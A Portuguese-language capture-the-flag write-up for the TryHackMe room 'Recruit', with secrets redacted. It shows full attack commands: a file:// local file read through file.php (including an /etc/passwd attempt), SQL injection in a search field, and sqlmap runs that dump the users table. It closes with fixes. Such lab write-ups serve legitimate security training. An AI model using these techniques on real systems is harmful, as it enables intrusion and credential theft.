> Este writeup está disponível em dois idiomas: [English](writeup-en.md) | **Português (Brasil)**

# Recruit (TryHackMe)

Writeup da room [Recruit](https://tryhackme.com/room/recruitwebchallenge), do primeiro scan até o login de administrador. Senhas, flags e respostas estão como `[REDACTED]`.

`SEU_IP` é o IP da sua VPN (`ip a show tun0`), e `IP_DA_MAQUINA` é o IP do alvo.

## Resumo

| Etapa | O que permitiu passar |
|---|---|
| Visitante → `hr` | Log de e-mail exposto na web e leitura de arquivos locais pelo `file.php` |
| `hr` → admin | SQL injection no campo de busca do painel |

## Índice

1. [Reconhecimento](#1-reconhecimento)
2. [O mail.log](#2-o-maillog)
3. [O que o file.php aceita](#3-o-que-o-filephp-aceita)
4. [Lendo o config.php](#4-lendo-o-configphp)
5. [O campo de busca](#5-o-campo-de-busca)
6. [De hr para admin com o sqlmap](#6-de-hr-para-admin-com-o-sqlmap)
7. [Correções](#7-correções)

## 1. Reconhecimento

Antes de qualquer exploração, coloquei o IP da máquina no `/etc/hosts`:

```bash
echo "IP_DA_MAQUINA recruit.thm" | sudo tee -a /etc/hosts
```

![IP da máquina no /etc/hosts](../images/01-etc-hosts.png)

Agora sim, o scan:

```bash
rustscan -a IP_DA_MAQUINA
```

![Resultado do RustScan](../images/02-rustscan.png)

```text
PORT   STATE SERVICE REASON
22/tcp open  ssh     syn-ack ttl 62
53/tcp open  domain  syn-ack ttl 62
80/tcp open  http    syn-ack ttl 62
```

A 22 é SSH, e sem credencial ela fica para depois. A 53 é DNS e poderia ter alguma informação, mas não precisei dela para chegar às flags. Comecei pela 80.

O site tem duas páginas acessíveis sem login, a principal e a de perguntas frequentes da API:

![Página principal, com o login](../images/03-login.png)
![Perguntas frequentes da API](../images/04-api-faq.png)

A segunda mostra um possível vetor de ataque, um endpoint que recebe uma URL:

```text
/file.php?cv=<URL>
```

Antes de mexer nele, enumerei o resto do site com o gobuster:

```bash
gobuster dir -u http://recruit.thm/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

![Diretórios encontrados pelo gobuster](../images/05-gobuster.png)

## 2. O mail.log

Testando os caminhos que apareceram, o que mais interessa é o `/mail/mail.log`. Este é o trecho que chama atenção:

```text
As discussed during deployment:
- HR login credentials (username: hr) are currently stored in the application
  configuration file (config.php) for ease of access during
  the initial rollout phase.
- Administrator credentials are NOT stored in the application
  files and are securely maintained within the backend database.
```

Ele entrega o caminho das duas flags. O usuário é `hr` e a senha está no `config.php`. A do administrador está no banco de dados.

Já sei para onde ir, falta saber como.

## 3. O que o file.php aceita

Se o `file.php` recebe uma URL, a primeira dúvida é se ele busca qualquer uma. Para descobrir, abri um servidor na minha máquina, em uma pasta vazia, porque esse comando expõe a pasta atual:

```bash
python3 -m http.server 8000
```

![Servidor HTTP aguardando na porta 8000](../images/06-http-server.png)

Em outro terminal, pedi para o alvo buscar um arquivo nele:

```bash
curl -s -i "http://recruit.thm/file.php?cv=http://SEU_IP:8000/teste"
```

![Resposta do file.php para uma URL http](../images/07-curl-http.png)

O `file.php` respondeu `Only local files are allowed`, e no meu servidor não chegou nada. Tudo indica que a URL é recusada antes de o alvo tentar a conexão.

Minha hipótese foi que ele só aceitava arquivos do próprio site, então bastaria usar o endereço dele. Testei com o `mail.log`, que eu já sabia que existia:

```console
$ curl -s -i "http://recruit.thm/file.php?cv=http://recruit.thm/mail/mail.log"
HTTP/1.1 200 OK
Server: Apache/2.4.41 (Ubuntu)
Content-Length: 28
Content-Type: text/html; charset=UTF-8

Only local files are allowed
```

Mesma recusa, então a hipótese caiu. O que eu sabia até aqui:

| Teste | Host | Esquema | Resultado |
|---|---|---|---|
| 1 | Minha máquina | `http://` | Recusado |
| 2 | O próprio alvo | `http://` | Recusado |

O host mudou e nada aconteceu. A suspeita passa para a coluna que não mudou.

A aplicação pede uma URL, mas recusa `http://` dizendo que só aceita arquivos locais. Pesquisei se existe um esquema de URL para arquivo local, e existe: o `file://`, definido na [RFC 8089](https://www.rfc-editor.org/info/rfc8089/). O formato é `file://host/caminho`. Como o host quase sempre é a própria máquina, ele costuma ser omitido, e por isso sobram três barras:

```console
$ curl -s -i "http://recruit.thm/file.php?cv=file:///etc/passwd"
HTTP/1.1 200 OK
Server: Apache/2.4.41 (Ubuntu)
Content-Length: 13
Content-Type: text/html; charset=UTF-8

Access denied
```

A resposta mudou de `Only local files are allowed` para `Access denied`. Ou seja, o `file://` foi aceito, mas o `/etc/passwd` não. Talvez só a pasta do site seja liberada.

## 4. Lendo o config.php

O servidor é um Apache no Ubuntu, e a pasta padrão dele é `/var/www/html`. Juntando com o que o `mail.log` contou, o arquivo a pedir é este:

```text
http://recruit.thm/file.php?cv=file:///var/www/html/config.php
```

Por que não abrir o `/config.php` direto no navegador? Porque o resultado é diferente:

| Acesso | O que o servidor faz | O que volta |
|---|---|---|
| `/config.php` | O Apache entrega ao PHP, que executa | Só o que o código imprime |
| `file.php?cv=file:///...` | O PHP lê o arquivo como texto | O código-fonte, se a leitura for permitida |

![Código do config.php com a senha do hr](../images/08-config-php.png)

A senha do `hr` está na variável `$HR_PASSWORD`. Agora é só logar e pegar a primeira flag:

![Login como hr](../images/09-login-hr.png)
![Painel do hr com a primeira flag](../images/10-flag-hr.png)

## 5. O campo de busca

Para a segunda flag preciso ser admin. O `mail.log` já disse que essa credencial está no banco de dados, e o painel do `hr` tem um campo de busca de candidatos, que provavelmente consulta esse banco. É por ele que comecei.

O primeiro teste é colocar uma `'` no campo e ver o que volta:

```text
SQL Error:
You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '%'' at line 1
```

A aspa quebrou a consulta, então o que eu digito entra direto no SQL. O erro também conta que o banco é MySQL, e o `%'` que sobrou sugere uma busca do tipo `LIKE '%texto%'`.

## 6. De hr para admin com o sqlmap

Em vez de explorar na mão, usei o sqlmap. O campo de busca fica atrás do login, então a ferramenta precisa do cookie da sessão. O jeito mais simples de entregar isso é salvar a requisição inteira pelo Burp:

1. Em Proxy → Intercept, abri o navegador do Burp e deixei o Intercept desligado.
2. Nesse navegador, loguei como `hr`. A sessão do Firefox não vale aqui.
3. Busquei o nome de um candidato que existe, sem a aspa.
4. Em Proxy → HTTP history, cliquei com o botão direito na requisição da busca, depois em Copy to file, e salvei como `burp.txt`.

Também dá para copiar o conteúdo da aba Raw e colar em um arquivo.

O nome precisa existir porque algumas técnicas comparam a página com resultado e a página sem resultado. Se a busca já parte vazia, fica mais difícil ver a diferença.

```http
GET /dashboard.php?search=NOME_DO_CANDIDATO HTTP/1.1
Host: recruit.thm
Cookie: PHPSESSID=[REDACTED]
```

O parâmetro da busca é o `search`. Com o arquivo pronto, pedi a lista de bancos. O `-r` lê a requisição do arquivo, já com o cookie:

```bash
sqlmap -r burp.txt --dbs
```

![Técnicas de injeção e bancos encontrados](../images/11-sqlmap-dbs.png)

O sqlmap confirmou a injeção no `search` por quatro técnicas, incluindo `UNION` com 4 colunas. Dos seis bancos, o da aplicação é o `recruit_db`:

```bash
sqlmap -r burp.txt -D recruit_db --tables
```

![Tabelas do recruit_db](../images/12-sqlmap-tables.png)

São duas tabelas, `candidates` e `users`. A que interessa é a `users`:

```bash
sqlmap -r burp.txt -D recruit_db -T users --dump
```

![Conteúdo da tabela users](../images/13-sqlmap-users.png)

Só há um registro, o do admin. Com a senha dele, basta voltar para a tela de login e pegar a última flag: `[REDACTED]`.

## 7. Correções

- Tirar o `mail.log` da pasta do site.
- Não deixar o `file.php` receber uma URL. Ele pode receber o ID do currículo e buscar o arquivo em uma pasta só para isso.
- Não guardar senha no `config.php`.
- Usar prepared statements na busca de candidatos.
- Não mostrar o erro do MySQL para o usuário.
- Guardar as senhas do banco com hash.

## Referências

- [RFC 8089: The "file" URI Scheme](https://www.rfc-editor.org/info/rfc8089/)
- [File URI scheme](https://en.wikipedia.org/wiki/File_URI_scheme)
